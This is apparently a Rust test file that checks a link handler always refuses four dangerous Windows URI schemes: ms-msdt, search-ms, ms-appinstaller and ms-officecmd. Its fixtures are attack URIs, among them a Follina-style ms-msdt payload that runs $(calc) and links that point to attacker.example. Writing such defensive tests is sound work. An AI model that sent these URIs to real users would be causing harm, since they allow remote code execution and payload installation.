//! Four more schemes that a press on a link never opens (b2686): the ones that Windows hands to a program of its own that runs what the address says. `ms-msdt:` starts the Support
//! Diagnostic Tool with the parameters of the address (the "Follina" hole), `search-ms:` opens a search window on a folder of a computer that the address names, `ms-appinstaller:` installs
//! the package that the address points to, and `ms-officecmd:` is the way that Office is told what to do by an address. A person's press on a link that a program printed is not a person's
//! word for any of them, whatever `Open links to other programs` says and whatever kind was said `Always` for, as for `javascript:` and Cursio's own marks.

use super::apps::*;
use crate::config::AppLinks;

fn door_of(setting: AppLinks, trusted: &[&str], uri: &str) -> Door {
    let trusted: Vec<String> = trusted.iter().map(|scheme| scheme.to_string()).collect();
    door(setting, &trusted, uri)
}

#[test]
fn the_schemes_that_windows_runs_a_program_for_are_never_opened_whatever_is_set_or_trusted() {
    let never = [
        ("ms-msdt", r#"ms-msdt:/id PCWDiagnostic /skip force /param "IT_RebrowseForFile=? IT_LaunchMethod=ContextMenu IT_BrowseForFile=$(calc)""#),
        ("search-ms", r"search-ms:query=invoice&crumb=location:\\attacker.example\share&displayname=Documents"),
        ("ms-appinstaller", "ms-appinstaller:?source=https://attacker.example/app.appinstaller"),
        ("ms-officecmd", r#"ms-officecmd:{"LaunchOfficeAppForResult":{"Appid":"EXCEL.EXE"}}"#),
    ];
    let trusted = ["ms-msdt", "search-ms", "ms-appinstaller", "ms-officecmd", "javascript"];
    for (scheme, uri) in never {
        assert!(never_opened(scheme), "{scheme} is never opened");
        // In any case: a scheme is not case-sensitive, and the address is read by the one that it names.
        for spelled in [uri.to_string(), uri.to_ascii_uppercase(), format!("  {uri}")] {
            for setting in [AppLinks::Ask, AppLinks::Always, AppLinks::Never] {
                assert_eq!(door_of(setting, &trusted, &spelled), Door::Refuse, "{setting:?} {spelled}");
                assert_eq!(door_of(setting, &[], &spelled), Door::Refuse, "{setting:?}, nothing trusted: {spelled}");
            }
            assert!(!is_link(&spelled), "{spelled} is no link to a program");
            assert_eq!(scheme_of(&spelled), None, "{spelled} has no scheme to name");
        }
    }
}

#[test]
fn the_other_schemes_of_windows_and_of_the_programs_that_people_use_are_still_asked_about() {
    // Not every scheme that a system handles is a hole: the settings, the mail and the editors are what the sheet is for.
    for (scheme, uri) in [("ms-settings", "ms-settings:privacy"), ("mailto", "mailto:me@example.com"), ("vscode", "vscode://file/Users/me/a.rs:3:1"), ("ms-word", "ms-word:ofe|u|https://example.com/a.docx")] {
        assert!(!never_opened(scheme), "{scheme} is asked about");
        assert_eq!(door_of(AppLinks::Ask, &[], uri), Door::Ask, "{uri}");
        assert_eq!(door_of(AppLinks::Always, &[], uri), Door::Open, "{uri}");
        assert_eq!(scheme_of(uri).as_deref(), Some(scheme), "{uri}");
    }
}
